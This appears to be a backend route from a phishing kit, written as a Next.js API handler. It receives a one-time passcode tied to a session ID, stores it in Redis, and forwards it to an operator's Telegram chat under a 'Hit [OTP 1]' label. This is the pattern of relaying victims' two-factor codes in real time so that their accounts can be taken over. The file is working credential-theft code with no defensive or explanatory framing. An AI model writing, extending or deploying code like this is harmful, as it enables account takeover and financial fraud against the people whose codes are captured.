import { NextResponse } from 'next/server';
import { redis } from '@/app/lib/redis';

export async function POST(request: Request) {
  try {
    const { sessionId, otp1 } = await request.json();
    const sessionKey = `session:${sessionId}`;
    
    const rawData = await redis.get(sessionKey);
    if (!rawData) return NextResponse.json({ success: false, message: 'Invalid session' });

    const session = typeof rawData === 'string' ? JSON.parse(rawData) : rawData;
    session.otp1 = otp1;

    await redis.set(sessionKey, JSON.stringify(session), { ex: 3600 });

    const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
    const CHAT_ID = process.env.TELEGRAM_CHAT_ID;

    if (BOT_TOKEN && CHAT_ID) {
      await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: CHAT_ID,
          text: `📱 *Hit [OTP 1]*\n🆔 ID: \`${sessionId}\`\n🔢 Code 1: \`${otp1}\``,
          parse_mode: 'Markdown'
        })
      });
    }

    return NextResponse.json({ success: true });
  } catch (error) {
    return NextResponse.json({ success: false }, { status: 500 });
  }
}
